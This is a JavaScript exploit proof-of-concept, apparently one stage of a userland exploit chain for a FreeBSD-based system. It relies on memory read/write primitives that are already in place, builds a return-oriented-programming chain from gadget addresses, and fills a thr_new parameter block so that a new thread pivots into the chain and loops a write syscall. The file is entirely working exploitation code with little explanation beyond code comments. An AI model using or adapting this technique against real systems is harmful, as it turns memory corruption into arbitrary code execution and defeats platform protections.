// Validate a looping syscall thread built from the thread's own stack.
// thr_new sets rsp = (stack_base+stack_size)&~0xf - 8 and writes a 0 sentinel
// there. start_func = pop_rax consumes the sentinel and returns into a ROP
// chain at stack_base+stack_size that loops write(6,"A",1) forever.
function poc_run() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;

  const pfd = malloc(8);
  const src = malloc(16);
  const rbuf = malloc(0x100);
  const param = malloc(0x68);
  const tstack = malloc(0x800);
  const tls = malloc(0x40);
  const ctid = malloc(8);
  const ptid = malloc(8);
  const ts = malloc(0x10);

  write8(src, 0x41);
  write64(ts, 0);
  write64(ts + 8, 50000000);

  // Thread ROP chain at tstack + 0x400: loop write(6, src, 1).
  const H = tstack + 0x400;
  let o = H;
  const q = (v) => { write64(o, v); o += 8; };
  const pair = (g, v) => { q(g); q(v); };
  pair(t.pop_rax, 4);       // write
  pair(t.pop_rdi, 6);       // fd
  pair(t.pop_rsi, src);     // buf
  pair(t.pop_rdx, 1);       // count
  pair(t.pop_rcx, 0);
  pair(t.pop_r8, 0);
  pair(t.pop_r9, 0);
  q(t.syscall_wrapper);
  q(t.pop_rsp);
  q(H);

  for (let i = 0; i < 0x68; i++) write8(param + i, 0);
  write64(param + 0x00, t.pop_rax);  // consumes sentinel, returns into chain
  write64(param + 0x08, 0);
  write64(param + 0x10, tstack);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tls);
  write64(param + 0x28, 0);
  write64(param + 0x30, ctid);
  write64(param + 0x38, ptid);
  write32(param + 0x40, 0);
  write64(param + 0x48, 0);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'pfd', addr: pfd, length: 8 },
    { tag: 'ctid', addr: ctid, length: 8 },
    { tag: 'ptid', addr: ptid, length: 8 },
    { tag: 'rbuf', addr: rbuf, length: 8 },
    { tag: 'chain', addr: H, length: 32 },
  ];

  return [
    { rax: SYSCALL.pipe, address: t.syscall_wrapper, args: [pfd, 0, 0, 0, 0, 0], tag: 'pipe' },
    { rax: SYSCALL.write, address: t.syscall_wrapper, args: [6, src, 1, 0, 0, 0], tag: 'seed_write' },
    { address: base + 0x1d470, args: [param, 0x68], tag: 'thr_new_loop' },
    { rax: SYSCALL.nanosleep, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'nanosleep_50ms' },
    { rax: SYSCALL.read, address: t.syscall_wrapper, args: [5, rbuf, 0x100, 0, 0, 0], tag: 'read_pipe' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
